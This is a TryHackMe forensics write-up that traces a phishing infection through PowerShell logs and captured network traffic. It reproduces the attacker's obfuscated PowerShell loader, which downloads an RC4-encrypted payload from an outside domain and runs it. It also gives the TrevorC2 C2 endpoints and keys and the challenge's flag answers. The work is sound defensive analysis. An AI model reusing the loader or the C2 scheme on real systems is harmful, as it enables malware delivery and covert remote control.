---
tags:
  - CTF
  - TryHackMe
  - writeup
  - forensics
  - malware-analysis
  - powershell-logging
  - evtx
  - pcap-analysis
  - rc4
  - aes-256
  - trevoc2
  - c2-traffic
  - lfi
  - static-analysis
  - dotnet
  - steganography
difficulty: Medium
platform: TryHackMe
date: 2026-04-24
status: Pwned ✅
flags:
  flag: THM{m45k3d_tr4ff1c_0v3r_c0v3rt_ch4nn3lz}
---

# Phishing Forensics — TryHackMe

---

## Summary

A finance department employee (Jim) executed a malicious PowerShell script delivered via phishing email. The script (`updates.ps1`) downloaded an RC4-encrypted second-stage payload from `api-edgecloud.xyz`, decrypted it using a hardcoded key, and executed the resulting binary (`amdfendrsr.exe`). The binary was a TrevorC2 .NET client that established a covert C2 channel with `34.174.57.99`, hiding AES-256 encrypted commands inside HTML responses using the `oldcss=` field, and exfiltrating command output via base64-encoded `guid=` GET parameters. Static analysis of the EVTX logs and PCAP, combined with RC4 and AES decryption, revealed the attacker's full command history and the flag.

---

## Flags

| Flag | Value |
|---|---|
| Flag | `THM{m45k3d_tr4ff1c_0v3r_c0v3rt_ch4nn3lz}` |

---

## Artifacts

| File | Description |
|---|---|
| `Powershell-Operational.evtx` | Windows PowerShell event log from victim workstation |
| `traffic.pcapng` | Network capture of victim traffic during and after compromise |

> [!important]
> **Static Analysis Only**
> These artifacts contain real malware. The entire challenge can be completed through static analysis. Never execute the binary outside a controlled VM environment.

---

## Enumeration

Parse the EVTX log with chainsaw:

```bash
chainsaw dump Powershell-Operational.evtx --json > ps_log.json
```

Key event IDs in PowerShell Operational log:
- `4104` — Script Block Logging (captures executed script content)

EventRecord 45 contains the malicious script block from `C:\Users\jim\Downloads\updates.ps1`.

---

## Step 1 — PowerShell Script Analysis (EventRecord 45)

The script block logged by Event ID 4104:

```powershell
$k = [System.Text.Encoding]::UTF8.GetBytes(('X9vT3pL'+'2QwE'+'8xR6'+'ZkYhC4'+'s'))
$h = (New-Object System.Net.WebClient).DownloadString((-join('ht','tp','://','api-edg','e','cl','oud.xy','z/amd.bi','n'))) -replace ('\\'+'s'),''
$b = for($x=0; $x -lt $h.Length; $x+=2) { [Convert]::ToByte($h.Substring($x, 2), 16) }

$s = 0..255
$j = 0
for ($i = 0; $i -lt 256; $i++) {
    $j = ($j + $s[$i] + $k[$i % $k.Count]) % 256
    $temp = $s[$i]; $s[$i] = $s[$j]; $s[$j] = $temp
}

$i = $j = 0
$d = foreach ($byte in $b) {
    $i = ($i + 1) % 256
    $j = ($j + $s[$i]) % 256
    $temp = $s[$i]; $s[$i] = $s[$j]; $s[$j] = $temp
    $byte -bxor $s[($s[$i] + $s[$j]) % 256]
}

$p = $env:TEMP + '\amdfendrsr.exe'
[System.IO.File]::WriteAllBytes($p, $d)
Start-Process $p
```

**What it does:**
1. Reconstructs key `X9vT3pL2QwE8xR6ZkYhC4s` from concatenated string fragments (evasion)
2. Downloads hex-encoded payload from `http://api-edgecloud.xyz/amd.bin`
3. RC4-decrypts the payload using the key
4. Writes decrypted binary to `%TEMP%\amdfendrsr.exe`
5. Executes it

**Answers from log analysis:**

| Question | Answer |
|---|---|
| External domain | `api-edgecloud.xyz` |
| Encryption algorithm | RC4 |
| Decryption key | `X9vT3pL2QwE8xR6ZkYhC4s` |

> [!tip]
> **String Concatenation as Evasion**
> Malware authors split strings across concatenation operations (`'X9vT3pL'+'2QwE'+...`) to evade signature-based detection and simple string searches. Reconstruct them by joining the fragments before analysis.

---

## Step 2 — PCAP Analysis: Payload Download

```bash
# Find HTTP transactions
tshark -r traffic.pcapng -Y "http" -T fields \
  -e frame.number -e frame.time -e ip.src -e ip.dst \
  -e http.request.full_uri -e http.response.code -e http.content_length

# Find DNS resolution for the C2 domain
tshark -r traffic.pcapng -Y "dns" -T fields \
  -e frame.time -e dns.qry.name -e dns.a | grep api-edge
```

Frame 1675 — server response containing the payload:

```
34.174.85.91 -> 10.0.2.15   HTTP/1.0 200 OK
Date: Fri, 10 Apr 2026 05:28:23 GMT
Server: SimpleHTTP/0.6 Python/3.11.2
Content-Length: 18432
```

| Question | Answer |
|---|---|
| Timestamp of payload response | `Fri, 10 Apr 2026 05:28:23 GMT` |

> [!note]
> **SimpleHTTP Server as C2 Infrastructure**
> The `Server` header revealed the C2 was running Python's built-in SimpleHTTPServer. This is common in low-budget or quick-turnaround attacks. It's trivially fingerprinted in PCAP analysis.

---

## Step 3 — Payload Extraction and Decryption

The HTTP objects export failed; extract raw payload via tshark field:

```bash
tshark -r traffic.pcapng \
  -Y "ip.src == 34.174.85.91 and http.response" \
  -T fields -e http.file_data 2>/dev/null | tr -d '\n' | xxd -r -p > amd.bin

file amd.bin
# ASCII text, with very long lines (18432) — hex-encoded payload
```

RC4 decrypt using the recovered key:

```python
key = b'X9vT3pL2QwE8xR6ZkYhC4s'

with open('amd.bin', 'rb') as f:
    raw = f.read().decode().replace(' ','').replace('\n','').strip()

b = bytes.fromhex(raw)

# RC4 KSA
s = list(range(256))
j = 0
for i in range(256):
    j = (j + s[i] + key[i % len(key)]) % 256
    s[i], s[j] = s[j], s[i]

# RC4 PRGA
i = j = 0
out = []
for byte in b:
    i = (i + 1) % 256
    j = (j + s[i]) % 256
    s[i], s[j] = s[j], s[i]
    out.append(byte ^ s[(s[i] + s[j]) % 256])

result = bytes(out)
with open('amdfendrsr.exe', 'wb') as f:
    f.write(result)
```

```bash
sha256sum amdfendrsr.exe
# e3d39d42df63c6874780737244370ba517820f598fd2443e47ff6580f10c17cb

file amdfendrsr.exe
# PE32 executable (MZ header: 4d5a90)
```

| Question | Answer |
|---|---|
| SHA-256 of decrypted payload | `e3d39d42df63c6874780737244370ba517820f598fd2443e47ff6580f10c17cb` |

---

## Step 4 — C2 Traffic Analysis

PCAP reveals two distinct C2 communication patterns with `34.174.57.99:80`:

```
GET http://34.174.57.99/images?guid=<base64>   <- client sends encrypted output
GET http://34.174.57.99/                        <- client polls for commands
```

Server responses contain commands hidden in HTML inside `oldcss=` fields.

| Question | Answer |
|---|---|
| C2 URL | `http://34.174.57.99/images?guid=` |

> [!note]
> **TrevorC2 Traffic Pattern**
> TrevorC2 disguises C2 as normal web browsing. Commands are hidden in HTML responses using a configurable CSS field tag (`oldcss=`). Client output is base64-encoded and sent as a GET parameter. Both are AES-256 encrypted, making them look like random base64 blobs to casual inspection.

---

## Step 5 — Binary Analysis and C2 Decryption

The binary is a .NET assembly. Use monodis for static analysis:

```bash
strings amdfendrsr.exe | grep -iE "(key|aes|cipher|sha256)"
# CIPHER, AesManaged, SHA256Managed, TrevorC2Client, ConnectTrevor
```

```bash
monodis amdfendrsr.exe | grep -A10 "createaeskey\|CIPHER"
```

Key findings from IL decompilation:

```csharp
.field private static literal string CIPHER = "M4squ3r4d3Th3P4ck3tSt34lthM0d31337"

// CreateAesKey method:
// SHA256(UTF8("M4squ3r4d3Th3P4ck3tSt34lthM0d31337")) -> ToBase64String -> used as AES key
```

AES configuration from IL:
- Mode: CBC
- Padding: PKCS7 (value 2)
- Block size: 128 bits
- Key size: 256 bits
- IV: prepended to ciphertext

| Question | Answer |
|---|---|
| C2 encryption | AES-256-CBC, key = SHA256(`M4squ3r4d3Th3P4ck3tSt34lthM0d31337`) |

---

## Step 6 — Decrypt C2 Commands and Recover Flag

```python
import base64, hashlib
from Crypto.Cipher import AES

passphrase = b'M4squ3r4d3Th3P4ck3tSt34lthM0d31337'
key_bytes = hashlib.sha256(passphrase).digest()

def decrypt(enc_b64):
    data = base64.b64decode(enc_b64 + '==')
    iv = data[:16]
    ct = data[16:]
    cipher = AES.new(key_bytes, AES.MODE_CBC, iv)
    pt = cipher.decrypt(ct)
    pad = pt[-1]
    return pt[:-pad].decode('utf-8', errors='replace')
```

Decrypted server commands (oldcss= values):

| Order | Command |
|---|---|
| 1 | `nothing` (beacon check) |
| 2 | `DESKTOP-I6C5C7M::::whoami /all` |
| 3 | `nothing` |
| 4 | `DESKTOP-I6C5C7M::::ipconfig /all` |
| 5 | `nothing` |
| 6 | `DESKTOP-I6C5C7M::::echo THM{m45k3d_tr4ff1c_0v3r_c0v3rt_ch4nn3lz}` |
| 7 | `nothing` |

**Flag: `THM{m45k3d_tr4ff1c_0v3r_c0v3rt_ch4nn3lz}`**

---

## Attack Chain Summary

```
Phishing email -> Jim runs updates.ps1
-> updates.ps1: RC4 key = X9vT3pL2QwE8xR6ZkYhC4s
-> Downloads hex payload from api-edgecloud.xyz/amd.bin (34.174.85.91)
-> RC4 decrypt -> amdfendrsr.exe (TrevorC2 .NET client)
-> Writes to %TEMP%\amdfendrsr.exe -> executes
-> C2 beacon to 34.174.57.99:80
-> Commands hidden in HTML oldcss= field (AES-256-CBC)
-> Output exfiltrated via GET /images?guid= (AES-256-CBC + base64)
-> Attacker runs: whoami /all -> ipconfig /all -> echo flag
```

---

## Key Concepts

**RC4 Stream Cipher**
RC4 uses a Key Scheduling Algorithm (KSA) to initialize a permutation array, then a Pseudo-Random Generation Algorithm (PRGA) to produce a keystream XORed with plaintext. It has no IV and produces the same output for a given key and input. Recognizing the KSA pattern (`$s = 0..255`, double-swap loop over 256 iterations) in PowerShell is a reliable signature for RC4.

**TrevorC2 Covert Channel**
TrevorC2 is an open-source C2 framework designed to blend into normal HTTP traffic. Commands are embedded in HTML responses inside a configurable tag (here `oldcss=`). Client output is sent as GET parameters. All content is AES-256-CBC encrypted and base64-encoded. The traffic pattern mimics a user browsing a website — periodic GET requests to `/`, occasional POSTs or GETs with parameters.

**AES Key Derivation via SHA256**
The binary derives its AES key by SHA256-hashing a plaintext passphrase. The IL decompilation reveals the exact passphrase. This is a common pattern in .NET malware — the passphrase is a readable string in the binary, but requires one hash operation to produce the actual key material. Static analysis with monodis surfaces it directly.

**.NET Static Analysis with monodis**
.NET assemblies compile to CIL (Common Intermediate Language), not native code. `monodis` disassembles CIL to human-readable IL, exposing string literals, method names, and logic without execution. This is faster and safer than dynamic analysis for extracting hardcoded values like keys, URLs, and C2 parameters.

**EVTX PowerShell Script Block Logging**
Windows Event ID 4104 logs the full content of PowerShell script blocks when script block logging is enabled. This captures obfuscated scripts in their pre-execution form, making it invaluable for malware analysis. Even string concatenation obfuscation is visible — the log shows the assembled string before execution.

---

## Detection / Defense

| Control | What It Prevents |
|---|---|
| PowerShell Script Block Logging (Event 4104) | Captures obfuscated scripts before execution |
| AMSI (Antimalware Scan Interface) | Intercepts PowerShell payloads at runtime |
| DNS filtering / RPZ | Blocks resolution of malicious domains like `api-edgecloud.xyz` |
| HTTP content inspection | Detects hex-encoded payloads and unusual response patterns |
| Endpoint behavioral detection | Flags process spawning from `%TEMP%` directories |
| Network baseline anomaly detection | Identifies periodic beaconing patterns to new external IPs |
| Email gateway filtering | Blocks delivery of malicious script attachments |

---

## Tools Used

| Tool | Purpose |
|---|---|
| `chainsaw` | EVTX parsing and JSON dump |
| `tshark` | PCAP analysis, HTTP field extraction |
| `monodis` | .NET IL disassembly |
| `strings` | Binary string extraction |
| `python3` | RC4 and AES decryption scripting |
| `sha256sum` | Payload hash verification |
| `xxd` | Hex conversion |
| `base64` | Base64 decoding of C2 traffic |

---

## Lessons Learned

1. **Script block logging (Event 4104) is your best friend.** Even heavily obfuscated PowerShell is logged in near-plaintext form. If it's enabled on the victim, you can recover the full script without executing anything.

2. **Always check the HTTP Date header.** Tshark's `http.date` field extracts the server-provided timestamp directly. The frame timestamp and the HTTP Date header can differ — rooms that ask for a "server response timestamp" usually want the HTTP header value.

3. **Identify the C2 framework before trying to decrypt.** String analysis on the binary revealed TrevorC2 immediately (`TrevorC2Client`, `ConnectTrevor`). Knowing the framework tells you the traffic pattern, the encryption scheme, and where to look for keys — saving significant time vs. blackbox analysis.

4. **monodis is underrated for .NET malware.** It ships with Mono on Kali and disassembles .NET IL directly, exposing hardcoded strings that `strings` alone won't cleanly surface in context. Use it before reaching for a full decompiler.

5. **Covert channels hide in plain sight.** The TrevorC2 traffic looked like periodic browser activity — GET requests to a root URL, occasional requests with parameters. Without decryption, the content appears to be normal base64-encoded web data. Context (beaconing interval, fixed IP, no TLS) is what flags it as suspicious.

---

*TryHackMe — Phishing Forensics | Pwned*
